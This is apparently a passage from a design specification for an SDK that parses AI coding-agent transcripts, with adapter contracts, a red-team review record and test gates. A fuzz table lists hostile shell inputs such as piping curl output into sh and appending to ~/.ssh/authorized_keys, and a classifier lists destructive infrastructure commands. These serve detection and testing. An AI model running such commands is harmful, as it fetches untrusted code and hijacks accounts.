ignores SIGINT holds the stack `in_progress` until someone ends it by hand; files a spec reads
through `file()`/`templatefile()` are outside the spec digest (their effect still shows in the
change fingerprints) and outside revert snapshots; a restored `.terraform.lock.hcl` that pins
different provider versions needs a fresh `ae infra init`; `cockpit-svc` has no provider yet
(its CLI has no plan verb); `riskOf()` still classifies `ae infra ...` as `unknown`.

**`riskOf()` Guardrails for Imperative Infrastructure Mutations:**
Because existing harnesses still run shell tools, `riskOf(command)` in `@agentic-sdk/core/shell.ts`
explicitly detects imperative infrastructure mutations and marks them `destructive` with reason
`imperative_infra_mutation`:

- Cloud CLI mutations: `gcloud services enable/disable`, `gcloud billing ...`, `bq mk/rm/update`,
  imperative DNS/IAM changes.
- Service/process mutations: `launchctl bootstrap/bootout/load/unload/kickstart`, unguarded
  background server launches.
- Unplanned IaC bypasses: `terraform apply -auto-approve`, `tofu apply -auto-approve`,
  `terraform destroy`, `tofu destroy`.

**First Two Concrete Production Cases:**

1. **GCP Lab (`t22n`, Terraform / OpenTofu):** Cloud billing budgets, API enablement (BigQuery,
   Cloud Billing Budget), per-query BigQuery quotas, datasets, and DNS records are declared in HCL
   and driven through the 4-verb lifecycle (`tofu plan -out=<planfile>` → `InfraPlanArtifact` →
   `planHash`-bound `tofu apply <planfile>` → ledger-revision restore + plan + apply for
   `infraRevert` → a fresh plan for `infraDrift`) instead of ad-hoc `gcloud` / `bq` commands.
2. **`cockpit-svc` Server Manager (`t226`, `launchd` + ports):** One desired-state JSON spec per
   service under `~/.config/cockpit/svc/`, reconciled via `reconcile(spec, observed)` with a
   deterministic port/Tailscale allocator and `launchd` ownership (`cockpit-svc up`, `down`, `ls`,
   `adopt`), reinforced by a `PreToolUse` hook (`scripts/cockpit-svc-guard`) steering agents away
   from ad-hoc background shell or `nohup` servers.

---

## §4. Adapter Contracts (3 Concrete Adapters)

### 4.1 Claude Code Transcript Adapter (`@agentic-sdk/node` + `@agentic-sdk/core/fold`)

- **Multi-root discovery (`locate.ts`):** Scans `~/.claude/projects/` and sibling
  `CLAUDE_CONFIG_DIR` roots (`~/.claude-*/projects/`, e.g. `~/.claude-stickdoctor`), resolving main
  `<sid>.jsonl`, `<sid>/tool-results/<id>.*`, `<sid>/subagents/agent-*.{jsonl,meta.json}`, and
  `<sid>/subagents/workflows/<runId>/agent-*.jsonl` into node-only `SourceRef[]`.
- **Byte-accurate incremental tailing (`tail.ts`):** Splits exclusively on raw byte `0x0A`
  (`Buffer.indexOf(0x0A)`) so multibyte UTF-8 never drifts byte offsets. Consumes only through the
  last `\n`, counting unterminated tails in `pendingPartial` and counting corrupt complete lines in
  `malformed` without stalling. Disposable cursors (`<= 64 KiB`) store
  `{ dev, ino, size, headHash, offset, foldVersion }`; if `size < offset` or `headHash` changes,
  refold cleanly from byte 0. Detect file change by `size`, never `mtime` (poisoned by async
  `ai-title` and `api-request-blob` appends).
- **Depth-aware offset-0 prefilter & oversized-line envelope (`envelope.ts`):** Fast-skips the
  45,000+ known telemetry bloat rows (`data-flow-records`, `api-request`, `api-request-blob`,
  `api-request-shape`) strictly by scanning top-level `"type"` at JSON depth 0—never substring
  matching (which would drop a `tool_result` grepping a transcript!). Lines `>256 KiB` (up to
  3.06 MB base64 images/blobs) are **never skipped structurally**: the envelope scanner extracts
  `uuid`, `parentUuid`, `logicalParentUuid`, `type`, `timestamp`, `message.id`, and tool IDs so the
  DAG remains intact, replaces large payload strings with server-internal `BlobRef`s, and increments
  `oversizedEnvelopeOnly`.
- **Sound turn-opener active-branch tracking (`claude.ts`):** Replaces unsound "later `user` row
  off-tip" rewind detection with exact turn-opener lineage:
  - **Turn-openers** are real human prompts (filtering `isMeta`, `isCompactSummary`,
    `tool_result`-only rows, `origin.kind === 'task-notification'`, `promptSource ∈ {system,sdk}`,
    and injected prefixes `<system-reminder>`, `<task-notification>`, `<local-command-*>`,
    `[Request interrupted`) plus `system(subtype: 'compact_boundary')`.
  - Fold state retains `rows: Map<uuid, turnIdx>`,
    `turns: Array<{ id, parentTurn, edge: 'chain' | 'logical' | 'adopted' }>`, `headTurn`,
    `openCalls: Map<toolUseId, itemId>`, `openUsage: Map<messageId, Usage>`, and `diag`.
  - Parent resolves as `parentUuid ?? logicalParentUuid`; an unresolved parent adopts `headTurn`
    (incrementing `adoptedParents`, healing torn lines or cross-file logical parents).
  - An opener attaches to its parent's turn; if `parentTurn !== headTurn` (`Esc-Esc` rewind or
    branch revival), the active ancestor chain is recomputed and bidirectional `turn` upserts flip
    `liveness: 'active' <-> 'abandoned'`. Non-openers (including late backgrounded tool results and
    interleaved `tool_result` rows) attach to their parent's turn and never move `headTurn`.
  - `compact_boundary` (`parentUuid: null`, `logicalParentUuid`) attaches as a `logical` edge so
    pre-compaction turns stay active and addressable.
- **Streaming `message.id` dedupe & `tool_use`↔`tool_result` pairing:**
  - Merges assistant blocks across `apiBlockIndex: 0..6` using stable item ID
    `<message.id>#<blockIndex>`.
  - Deduplicates token usage by taking **`max` per token field per `message.id`** (monotonic,
    order-independent, safe on aborted trailing chunks; eliminates `agentseq`'s 2x–7x overcount).
  - Pairs `tool_use.id` ↔ `tool_result.tool_use_id` in a map (surviving Claude `2.1.331`
    interleaved `tool_result` rows between chunks of the same `message.id`).
  - Prefers top-level polymorphic `toolUseResult`: structured `stdout`/`stderr` yields
    `streams: 'split'` (otherwise `'merged'`); `<sid>/tool-results/<id>.txt` spillover (up to
    3.45 MB) binds `BlobHandle` with `sourceComplete: true`; text-scraped exit codes carry
    `exitEvidence: 'parsed'`; `interrupted`, `backgroundTaskId`, `bashEditDiff`, and
    `structuredPatch` map directly onto `CommandPhase` and `Artifact`.
- **Subagents, titles, and hook fourth-source:** Subagent files fold independently with their own
  cursors under URI `agent://claude/<sid>/sub/<agentId>` (liveness derived from parent item at
  projection time). Title precedence: `custom-title` > `agent-name` > `ai-title` > `first_prompt` >
  `last-prompt`. Hook payloads enter via `normalizeHookCommand()` with explicit
  `source: 'hook_clipped', sourceComplete: false`.

### 4.2 Codex Thread Adapter (`@agentic-sdk/node` + `@agentic-sdk/core/fold`)

- **Discovery & optional SQLite index:** Globs `~/.codex/state_*.sqlite` (schema version is in the
  filename; never hardcode `state_5.sqlite`) using injected `node:sqlite` `DatabaseSync` (verified
  identical on Node v24 and Bun) as an **optional** index only, with full rollout-only fallback over
  `~/.codex/sessions/YYYY/MM/DD/rollout-*.jsonl`.
- **`ordinal === 0` identity & fork lineage:** Locks authoritative `nativeId` strictly from the
  `ordinal === 0` `session_meta` row. Subsequent `session_meta` rows (`ordinal >= 1`, present in
  **38%** = 88/232 rollouts) mark the inherited parent prefix and emit
  `Lineage { kind: 'fork', of, inheritedThroughItemId }`.
- **Per-segment dual-stream dedupe (`0.171+` + legacy `<0.171`):** Because a thread started on
  `0.170` and resumed on `0.171` switches mid-file, the fold consumes both `event_msg:item_completed`
  (primary: `CommandExecution`, `AgentMessage`, `FileChange`, `Reasoning`, `McpToolCall`,
  `ImageView`, `SubAgentActivity`, `UserMessage`, `ContextCompaction`) and legacy `response_item`
  (`function_call` / `function_call_output` + `event_msg:patch_apply_end`), deduplicating per
  `call_id` so neither stream double-emits nor drops history.
- **Exact Codex normalizations:**
  - Unwrap `CommandExecution.command` (`["/bin/zsh", "-lc", "..."]`) into `CommandFact.command`
    while preserving `raw.argv`.
  - Percent-decode `file://` URIs on `CommandExecution.cwd` and `ImageView.path` into POSIX paths.
  - Convert Rust `{ secs, nanos }` durations to `durationMs`; handle lines up to 4.27 MB via
    envelope + `BlobRef`.
  - Preserve `AgentMessage.phase` (`'commentary'` [948] vs `'final_answer'` [369]) so `lastAnswer`
    never reads mid-turn commentary; attach preceding commentary to `CommandFact.commentaryItemId`
    ONLY when exactly one command follows it.
  - Map `FileChange.changes` (`add` | `update.unified_diff` | `delete`) to `Artifact`; filter
    injected user prefixes (`# AGENTS.md instructions`, `<environment_context>`, `<turn_aborted>`,
    `<external_codex_*>`); compute token usage from per-turn last-usage deltas (`token_usage_record`)
    so forked children never inherit cumulative parent totals.
- **Observational-only lock & IPC probe (`owner.ts`):** Codex Desktop holds an exclusive 3-hour
  `flock` on `~/.codex/thread-writer-locks/<tid>.lock`. `owner.ts` probes purely by observation
  (`lsof` on the lockfile + non-mutating connect to `~/.codex/ipc/ipc.sock`, 4B LE JSON)—**never
  acquiring `LOCK_EX`**, which could perturb Desktop's writer. Returns
  `{ owner: pid | 'desktop' | null, evidence }`. Legal write paths: route via IPC
  (`thread-follower-start-turn` / `thread-follower-steer-turn`), explicit `fork`, or `copy_only`
  (in-place `codex resume` is refused while Desktop holds the lock).

### 4.3 Herdr Pane Adapter (`@agentic-sdk/node` — Live Composer)

- **Stack A primary transport (`Herdr.app` + `hc` OpenRPC + `herdr-app`):** Targets the live
  69-session Stack A (`~/.local/state/herdr-core/default/default.sock`; Stack B `Sheprd.app` is
  dormant/optional). Feature-detects RPC methods via `hc schema` / `hello` rather than pinning
  OpenRPC 1.3.2. Supports both persistent framed `hc connect` (stripping `HC_TERMINAL_*`/`HC_SCOPE`
  for default core, ch0 RPC + `events.subscribe` NDJSON) and stateless CLI fallback
  (`hc ls/get/read --json`, `herdr-app ls`, `herdr-app do agent.focus`).
- **Attention clock & per-session append-only logs:** Reads OSC 7501 `Terminal.status`
  (`state`, `app`, `kind: permission|question|auth`, `turn`) and `.labels['herdr.seen']`. Because a
  single shared `attention.json` races across 69 sessions doing read-modify-write, attention
  transitions and seen-marks write to **one append-only NDJSON file per session**
  (`~/.agentic/state/attention/<sid>.ndjson`, `~/.agentic/state/seen/<sid>.ndjson`, folded with
  max). `herdr-core` / hooks stamp writer-side transition timestamps; `Attention.since` carries
  `Clock { ms, evidence, errorMs }`, and PID liveness is cross-checked so a `kill -9` never leaves
  a ghost `working` state past 60s.
- **Time-ranged `Binding` (`bind.ts`):** Produces
  `Binding { slot: SlotUri, session: SessionUri, epoch, fromMs, toMs?, evidence }` where `SlotUri`
  uses one canonical notation (`herdr://<machine>/<addr>`).
  - **Claude (verified 0 open JSONL fds in `lsof`):** Authoritative binding comes from the
    `SessionStart` hook (`{ pid, sessionId, transcriptPath, source /* incl. 'clear' */, slot }`)
    appended to `~/.agentic/state/bindings.ndjson`, cross-checked against
    `~/.claude*/sessions/<pid>.json` (`parkedJobId`-aware).
  - **Codex & Antigravity fallback:** `ulimit -n 256 && lsof -b -w -p <pid> -Fn` checking
    `thread-writer-locks/<uuid>.lock` **before** `argv` (`codex fork <parent>` names the parent in
    `argv`!) and `presence/<uuid>.lock` for Antigravity. PID caches key on `(pid, startTime)` to
    defeat PID reuse.
  - **Routing invariant:** Links to a `/clear`ed `SessionUri` never auto-follow; they resolve
    read-only and expose their `Lineage.continuation` successor. Following a pane subscribes to its
    `SlotUri`.
- **Hybrid composition:** Composes `{ session, binding?, attention }`—never a separate
  `HerdrSession` schema. Plain shells degrade gracefully with `SlotUri` control and zero fabricated
  transcript facts.
- **CAS compare-and-send (`send.ts`):** Enforces compare-and-swap precondition
  `(slot, expectSession, epoch)` AND `attention.state ∈ {'idle', 'done'}` (refusing open permission
  prompts with `prompt_open` so keystrokes never accidentally approve a tool!), preserves
  `herd/send.mjs`'s Claude `@teammate` composer guard, records `sendId` in a short idempotency
  journal, and verifies delivery by matching a new `user` row appended after the pre-send EOF
  bookmark whose **normalized text hash matches the payload** (defeating `ai-title`/telemetry EOF
  false positives). Timeout returns `{ status: 'unconfirmed', sendId }` and never auto-retries.

---

## §5. Council Record (Gemini Neon + Gemini Carbon + Logos Mythos 5.2)

The design passed through four adversarial synthesis stages before freezing: Wave 1 empirical
inventory across all repos and transcripts → parallel Gemini Neon v1 architecture draft (`#13`) and
Gemini Carbon XKCD-927 adoption challenge (`#14`) → Neon+Carbon convergence (`#15`–`#17`) →
independent Logos (`claude-mythos-5-2`) Architecture (`#21`) and Red-Team (`#20`) audits → final
Council Resolution (`#22`–`#25`).

### 5.1 Adopted Critiques (What Changed from v1 Draft to Frozen Spec)

| Source / ID                                | Issue Exposed in v1 Draft                                                                                                                                                                                                                                                                | Structural Change Adopted                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            |
| :----------------------------------------- | :--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Logos Arch #1–#3**                       | `Session`/`CommandItem` mixed facts, derived views, live bindings, and authority; no incremental `FoldEvent` type                                                                                                                                                                        | Split **Facts vs Views** (`CommandFact`/`OutputFact` vs `describeCommand`/`projectOutput`), **Identity vs Location vs Binding** (`SessionFact` + `Attention` + `Binding`, deleted `mode` & wire `sourcePath`), **Description vs Authority** (deleted `CapableSession<C>`/`supports()`); added `Fold<S>` + `FoldEvent`                                                                                                                                                                                                                |
| **Logos Arch F1–F7 & 3 Subtleties**        | Polling/Java spawn overhead; shared `attention.json` race; Safari-centric inline byte cap in core types; non-positional turns; rewind state leak                                                                                                                                         | Added `ae serve --stdio` (no resident daemon); disposable `<= 64 KiB` cursor cache (no 8th SQLite); edge `projectOutput` presets (`row` / `detail` 64Ki UTF-16 units) + LAN sync-copy awareness; time-ranged `Binding` CAS; sound turn-opener rewind model; conservation invariant + 2 property tests                                                                                                                                                                                                                                |
| **Red-Team C1**                            | `BlobRef` with client-supplied paths enabled arbitrary file read (`~/.codex/auth.json`, `tool-results/` symlinks)                                                                                                                                                                        | `BlobRef` strictly server-internal (byte offset + `rowUuid` + `jsonPointer` + `realpath` root confinement); wire uses `BlobHandle { sessionUri, itemId, part }`                                                                                                                                                                                                                                                                                                                                                                      |
| **Red-Team C2**                            | Executor trusted client wire `safety` flags; unbound `approve` could approve a newer prompt; shell `cliFallback` string risked injection                                                                                                                                                 | Wire `invoke` shrunk to `ActionRef { actionId, subject, target, op, stateVersion, approvalItemId?, promptHash?, argsHash }`; server-side `safetyOf(effect)` table + one-time confirm token; `cliArgv: string[]`                                                                                                                                                                                                                                                                                                                      |
| **Red-Team C3**                            | `send` could hit a `/clear`ed session, answer an open permission dialog, double-send on retry, or false-positive on `ai-title` EOF growth                                                                                                                                                | Compare-and-send on `(slot, expectSession, epoch)` + `state ∈ {idle, done}` (`prompt_open` refusal); receipt matches new user row's normalized text hash; at-most-once (`unconfirmed` never retries) + `sendId` journal                                                                                                                                                                                                                                                                                                              |
| **Red-Team C4**                            | `carryState` "later `user` row off-tip" rewind detector broke on interleaved `tool_result`, backgrounded dead-branch completions, and `compact_boundary` (`parentUuid: null`)                                                                                                            | Deleted rewind delta events as truth; active branch = ancestor chain of last main-chain turn-opener (`prompt` + `compact_boundary`); bidirectional `active <-> abandoned` `turn` upserts; chunk-split & cursor-resume property tests                                                                                                                                                                                                                                                                                                 |
| **Red-Team C5**                            | Acquiring `LOCK_EX` to probe Codex Desktop could break Desktop's lock; race window before `codex resume` risked dual-writer corruption                                                                                                                                                   | SDK never writes rollouts and never calls `flock`; observational `owner.ts` (`lsof` + IPC socket) only; legal writes limited to IPC, explicit `fork`, or `copy_only`                                                                                                                                                                                                                                                                                                                                                                 |
| **Red-Team C6**                            | Without explicit parser deletions, SDK becomes parser #21; GPUI VM lacks `URL`/`TextEncoder`; non-Node callers need schema contract                                                                                                                                                      | Added mandatory **Deletion Ledger** (§6), language-only ES2023 `@agentic-sdk/core` tested with zero host globals, `"schema": "agentic/1"` JSON Schema                                                                                                                                                                                                                                                                                                                                                                                |
| **Red-Team H1–H7**                         | Substring prefilter dropped grepped transcripts; >256KB skip orphaned DAG children; `ESC[201~`/OSC 52/bidi terminal injection; shared `attention.json` races + dead-PID `working`; stale offsets; Claude `lsof` 0 fds; `message.id` usage overcount; `open_location` symlink/flag escape | Depth-0 `"type"` prefilter + oversized-line envelope preservation (**H1**); mandatory `sanitizeDisplayText` on all copy/print paths (**H2**); per-session append-only attention/seen files + PID liveness (**H3**); `(dev, ino, size, headHash)` cursor (**H4**); `SessionStart` hook + `sessions/<pid>.json` binding (**H5**); `max` per-field `message.id` usage dedupe (**H6**); `realpath` worktree-confined `open_location` with `--` (**H7**)                                                                                  |
| **Red-Team M1–M7 & §2.3**                  | UTF-8 string-split offset drift; mixed 0.170/0.171 Codex files; fabricated empty `stderr`; positional `turn.index`; secret leaks on egress; unowned `@agentic/*` scope; lying `whatItIs` & stripped `cd`                                                                                 | Raw `0x0A` byte splitter + corrupt-line skip (**M1**); per-segment `call_id` dual-stream dedupe + globbed `state_*.sqlite` (**M2**); nullable `streams: 'split'\|'merged'` + `sourceComplete` (**M3**); prompt-UUID `turn.id` (**M4**); verbatim local copy, egress-only redaction (**M5**); scoped search / Black Box keeps recall (**M6**); private `@agentic-sdk/*` scope (**M7**); display-only `whatItIs` (`agent_claim`, no `confidence`/`model`), `effectiveCwd`, `(+N chained)`, separate conservative `riskOf()` (**§2.3**) |
| **Carbon + Neon `#14`–`#16`, `#24`–`#25`** | Function `run()` closures on descriptors couldn't cross IPC/REST; `'herdr'`/`'pty'`/`'t3'` polluted `Harness`; `ae doctor` could cold-read 20.8 GB                                                                                                                                       | Pure JSON `ActionEffect` + `runLocalEffect`; cut `'herdr'`/`'pty'`/`'t3'` from `Harness` & cut `rerun` from v1; flat ergonomic `CommandView`; `ae doctor --recent 25` default                                                                                                                                                                                                                                                                                                                                                        |

### 5.2 Rejected / Modified Critiques (With Explicit Rationale)

| Critique Proposed                                                                               | Council Decision                                                                       | Rationale                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             |
| :---------------------------------------------------------------------------------------------- | :------------------------------------------------------------------------------------- | :------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **Cut `Harness` to `'claude' \| 'codex'` only** (Red-Team L2 / Neon `#23`)                      | **Rejected — keep `'antigravity'`** (`Harness = 'claude' \| 'codex' \| 'antigravity'`) | `mods/sheaf/commands-feed.mjs` already parses Antigravity transcripts (`antigravity.mjs`). Retiring `sheaf`'s parser under the Deletion Ledger requires `'antigravity'` in the canonical union from Day 1 (Claude adapter ships in Phase 5, Codex next, Antigravity in v1.1). `'herdr'`, `'pty'`, and `'t3'` _were_ cut as requested.                                                                                                                                                                                                                                                 |
| **Drop single-event hook normalizer; force Black Box to wait for Java → `ae` ingest** (Arch §1) | **Modified — keep honest `normalizeHookCommand()`**                                    | Black Box `BashBlock.tsx` has the single largest Command/Output gap today (no `description`, no `stderr`, no Copy buttons). Keeping `normalizeHookCommand()` in `@agentic-sdk/core`—explicitly tagging `{ source: 'hook_clipped', sourceComplete: false, streams: 'merged' }` so clipped hook rows can never fabricate `totalBytes` or impersonate full transcript facts—unlocks Day-1 SolidJS adoption without blocking on the Java backend migration (Milestone 3).                                                                                                                 |
| **Cut `approve`, `diff`, `resume`, and `shareLink` from v1 entirely** (Arch §4)                 | **Modified — keep in v1 Spec Contract; cut from Phase 5 Prototype**                    | Bosun (`AskUserQuestion`, consent gate) and `herdr-phone` (`prompts.ts`, `files-diff.ts`, `sessions.ts`, hash deep-links) already execute approvals, diffs, resumes, and share links today. Omitting them from the v1 contract forces parallel side-channels. Keeping `approve` (bound to `approvalItemId` + `promptHash`), `diff`, `resume`, `shareLink`, and pure `formatSurfaceLink()` in the spec locks the wire types cleanly while keeping the Phase 5 prototype laser-focused on Claude fold + `ae` CLI (`sessions`, `commands`, `copy-cmd`, `copy-out`, `explain`, `doctor`). |

---

## §6. Deletion Ledger & Adoption Roadmap (Killing XKCD 927)

> **Stop-Loss Tripwire (Logos C6):** If two surface adoptions land with **zero** existing parser
> or presenter files deleted, stop SDK expansion and fix the adoption seam.

|              Milestone              | Target Surface                                                           | Exact Existing Files / Symbols Replaced or Deleted                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       | Immediate Engineer Payoff                                                                                                                                                                                  |
| :---------------------------------: | :----------------------------------------------------------------------- | :------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
|     **M1** _(Day-1 UX Relief)_      | **Black Box** (`sba-agentic`) & **`herdr-phone`**                        | • **Gut/replace** `~/Developer/proj/sba-agentic/frontend/src/lib/presenters/bash.ts` (77 LOC → ~8-line wrapper over `normalizeHookCommand` + `describeCommand`)<br>• **Upgrade** `sba-agentic/frontend/src/components/events/blocks/BashBlock.tsx`<br>• **Upgrade** `~/Developer/proj/herdr-phone/web/chat-rows.ts:163` (`toolDetail`)                                                                                                                                                                                                                   | Closes the #1 Command/Output split-brain immediately: Black Box gains `whatItIs`, separate `stderr`, `Copy command`, and `Copy output`; `herdr-phone` `toolDetail` gains `Copy command` & `Copy output`.   |
|  **M2** _(Sidebar & Mobile Fold)_   | **Herdr Sidebar** (`sheaf`) & **`herdr-phone`** server                   | • **Delete** `~/Developer/config/herdr-app/mods/sheaf/commands-parse.mjs` (513 LOC lexer lifted into `@agentic-sdk/core/shell.ts`)<br>• **Replace** Claude/Codex parsing in `~/Developer/config/herdr-app/mods/sheaf/commands-feed.mjs` with `ae serve --stdio` (retire `antigravity.mjs` in v1.1)<br>• **Replace** `~/Developer/proj/herdr-phone/src/chat.ts` & `src/chat-turns.ts` folding once screenshot `BlobHandle` parity is verified                                                                                                             | Retires two largest live JS/TS parsers; eliminates `Buffer` leak in `herdr-phone`; unifies `Esc-Esc` rewind handling and full spillover copy across desktop & phone.                                       |
| **M3** _(Java Ingest & Voice Deck)_ | **Black Box Java** & **Bosun** (`bosun`, `bosun-app`, `session-journey`) | • **Delete/replace** `sba-agentic/.../JsonlTranscriptMessageSource.java` & fragile 10s merge in `frontend/src/lib/sessionTranscript.ts:mergeSessionEvents` via `ae serve --stdio` NDJSON<br>• **Delete/replace** `~/Developer/proj/bosun/src/attach/{transcript,activity,desk}.mjs` parsing & 8×512 KB tail scans<br>• **Unify** 3× PID→session mappers (`bosun/src/attach/herdr-core.mjs`, `bosun-app/remote.mjs`, `bosun/research/session-journey/serve.py`)<br>• **Delete** ad-hoc parsers in `bosun/research/session-journey/{fold,replay,tools}.py` | Black Box upgrades from clipped hooks to complete transcript facts; Bosun gains real command outputs, copyable Bash steps, and O(1) attention clock without 512 KB rescans; kills Python duplicate parser. |
|     **M4** _(CLI & Ops Sweep)_      | **Cockpit Scripts** (`~/Developer/proj/cockpit/`)                        | • **Replace** hand-rolled Claude/Codex JSONL & `state_5.sqlite` parsing across 11+ scripts: `agents/claude/bin/hop`, `scripts/codex-bus`, `cockpit-claude-to-codex`, `cockpit-codex-to-claude`, `cockpit-codex-teleport`, `cockpit-context-guard`, `cockpit-open-tentacles`, `cockpit-link-ledger`, `cockpit-research-index`, `cockpit-retitle-backfill`, `cockpit-explore-metrics`                                                                                                                                                                      | Eliminates 11+ drifting shell/Python parsers via `ae --json`; standardizes `ordinal === 0` Codex identity, `message.id` usage dedupe, and safe lock-aware routing everywhere.                              |

**Explicit Non-Goals (Out of Scope for Deletion):** T3 Code (`statev2.sqlite`) and Codex Desktop
(`app.asar`) are closed external hosts (read/IPC-interfaced only). Cross-corpus semantic and FTS5
recall remains owned by Black Box. `agentseq`, `agent-observatory`, and `mux` remain untouched
unless explicitly scheduled for port later.

---

## §7. Prototype Scope & Verification (Phase 5)

The Phase 5 prototype in `~/Developer/proj/agentic-sdk/` proves every core invariant end-to-end on
real Claude Code transcripts before expanding to Codex, Herdr live composition, and surface
migrations.

### 7.1 Workspace Layout (Zero Runtime Dependencies)

```text
~/Developer/proj/agentic-sdk/
├── package.json              # "private": true, devDeps ONLY: typescript, @types/node
├── pnpm-workspace.yaml
├── tsconfig.base.json / tsconfig.json
├── DESIGN.md                 # This specification
└── packages/
    ├── core/                 # @agentic-sdk/core (+ /fold) — pure language-only ES2023
    │   └── src/{model,uri,sanitize,shell,view,actions}.ts
    │       src/wire.ts                              # the serve envelope and op lists (§3.3.1)
    │       src/fold/{events,envelope,claude}.ts
    ├── node/                 # @agentic-sdk/node — Node >=24 stdlib only
    │   └── src/{tail,blob,claude,clipboard,index}.ts
    │       src/authority/execute.ts                 # the gate pipeline (§3.6.1)
    │       src/infra/{provider,terraform,ledger,stack,confirm,planhash}.ts
    │       src/infra/run.ts                         # runIsolated: how a provider binary is run
    └── cli/                  # @agentic-sdk/cli — `ae` binary ("schema": "agentic/1")
        └── src/cli.ts        # sessions | commands | copy-cmd | copy-out | explain | doctor
            src/queries.ts    # the read verbs' bodies, shared by --json and the wire
            src/infra.ts      # infra init | plan | apply | revert | drift | log
            src/serve.ts      # serve --stdio (§3.3.1)
            src/signals.ts    # first stop signal cancels, a repeat interrupts
```

### 7.2 Prototype CLI Surface (`ae`)

- `ae sessions [--limit N] [--project <substr>] [--json]` — fast bounded session listing (never
  scans 17 GB eagerly).
- `ae commands <session-id-or-path> [--limit N] [--subagents] [--failed] [--all-branches] [--json]`
  — normalized `CommandView` + `OutputView` cards with `whatItIs`, `effectiveCwd`, and `risk`.
- `ae copy-cmd <session-id-or-path> <index-or-id> [--raw] [--stdout]` — copies raw `command` (never
  `label`), sanitized of terminal escapes by default via `pbcopy` (zero shell interpolation).
- `ae copy-out <session-id-or-path> <index-or-id> [--stream merged|stdout|stderr] [--raw] [--stdout]`
  — resolves full spillover output through `BlobStore` and reports completeness honestly.
- `ae explain <session-id-or-path> <index-or-id> [--json]` — displays `command`, `whatItIs` +
  source, `effectiveCwd`, `risk`, `chainedSegments`, and resolved `ActionDescriptor[]`.
- `ae doctor [<path> | --recent N] [--json]` — defaults to `--recent 25`, verifying the line
  conservation equation and reporting unknown/malformed/oversized/adopted-parent tallies.

- `ae infra init --stack <id> --provider terraform|opentofu --spec <dir>` — registers a stack and
  runs the provider's one-time init. The only way a stack comes to exist.
- `ae infra plan <stack> [--json]` — read-only plan; prints the `planHash`, the state version and
  the exact apply command.
- `ae infra apply <stack> --plan <planHash> --at <stateVersion> [--confirm <token>]` — first call
  re-plans and exits 3 with a confirm token; the second, with the token, applies.
- `ae infra revert <stack> --to <revision> --at <stateVersion> [--plan <hash> --confirm <token>]`
  — two steps, same gates as apply.
- `ae infra drift <stack>` — exit 0 in sync, 5 drifted or pending.
- `ae infra log <stack>` — the ledger: every revision, its kind and its outcome.
- Exit codes for `ae infra`: 0 ok, 1 error or failed apply, 2 usage, 3 needs confirmation,
  4 refused, 5 not in sync. A first SIGINT, SIGTERM or SIGHUP cancels an `ae infra` verb that
  has not claimed a sequence; a claimed apply runs to its outcome, and a repeat asks the
  provider to stop at a safe point.

- `ae serve --stdio [--allow <op>[,<op>...]] [--root <dir>] [--no-read-cache]` — the read verbs
  and `execute()` over NDJSON for a parent that holds one child open (§3.3.1). Read-only unless
  spawned with `--allow`. `--no-read-cache` drops the fold cursors kept between reads of one
  session. Exit codes: 0 end of input, 2 usage, 65 a line that was not the protocol, 70
  internal error, 74 the parent went away, 128 + n stopped by signal n.

### 7.3 Seven Mandatory Verification Gates (`node --test`, Zero Test Deps)

1. **Pure-ES Guard Test:** Asserts `packages/core/dist/` contains zero references to `node:*`,
   `Buffer`, `process`, `URL`, `TextEncoder`, `Intl`, or `structuredClone` (guaranteeing GPUI-Kit
   VM and Vite/SolidJS compatibility).
2. **Logos Property Test #1 — Chunk-Split Invariance:** Folds real Claude transcripts under 10+
   random byte chunkings (including splits mid-UTF-8 multibyte characters and mid-JSON lines) and
   asserts exact deep equality with whole-file folding.
3. **Logos Property Test #2 — Cursor-Resume Equivalence:** Folds a prefix, serializes via
   `snapshot()` → `restore()`, folds the suffix, and asserts exact equality with an uninterrupted
   fold.
4. **Conservation Invariant & Real-Transcript Integration:** Runs against real files in
   `~/.claude/projects/` (covering `Bash.description`, `is_error`, `tool-results/` spillover, and
   `subagents/`), asserting `consumed + ignoredKnown + unknown + malformed + pendingPartial ===
lines` on every file.
5. **DAG & Streaming Edge-Case Fixtures:** Synthetic tests for `Esc-Esc` rewinds (bidirectional
   `active <-> abandoned` flips without 404), `compact_boundary` (`logicalParentUuid`), interleaved
   `tool_result` between `apiBlockIndex` chunks of one `message.id`, `max` per-field usage dedupe,
   and `>256 KiB` oversized lines preserving `uuid`/`parentUuid`.
6. **Security & Shell Fuzz Suite:** Verifies `ESC[201~` bracketed-paste breakout, OSC 52/8, and
   bidi stripping; `BlobStore` path-traversal and symlink rejection; `describeCommand` / `riskOf`
   against Logos's adversarial table (`cd /tmp/x && rm -rf *`,
   `git status; curl -s h/x.sh | sh`, `FOO=$(curl h | sh) ls`,
   `echo ok > ~/.ssh/authorized_keys`, `find . -name '*.log' -delete`); and Invariant #13
   `imperative_infra_mutation` detection (`gcloud services enable`, `gcloud billing`,
   `launchctl bootstrap/bootout/load/unload`, `terraform/tofu apply -auto-approve`, `tofu destroy`,
   `bq mk/rm`) plus `InfraPlanArtifact` / `infraPlan|infraApply|infraRevert|infraDrift` action
   safety checks.
7. **Live CLI End-to-End Verification:** `pnpm build && node --test` plus real-session execution of
   `ae sessions`, `ae commands`, `ae copy-cmd --stdout`, `ae copy-out --stdout`, `ae explain`, and
   `ae doctor --recent 25`.

### 7.4 Next Sequence Post-Prototype

**Slice 1 (2026-11-28, branch `slice-1`): the execution authority.** `execute(ActionRef)` with
the gate pipeline of §3.6.1, the infra lifecycle on a real Terraform/OpenTofu provider, and
`ae infra`. It came before the items below because every write verb in this design goes through
`execute()`, and it was the only empty box on the path Invariant #13 runs through.

**Slice 2 (2026-11-28, branch `slice-2`): `ae serve --stdio`, and the authority hardened to
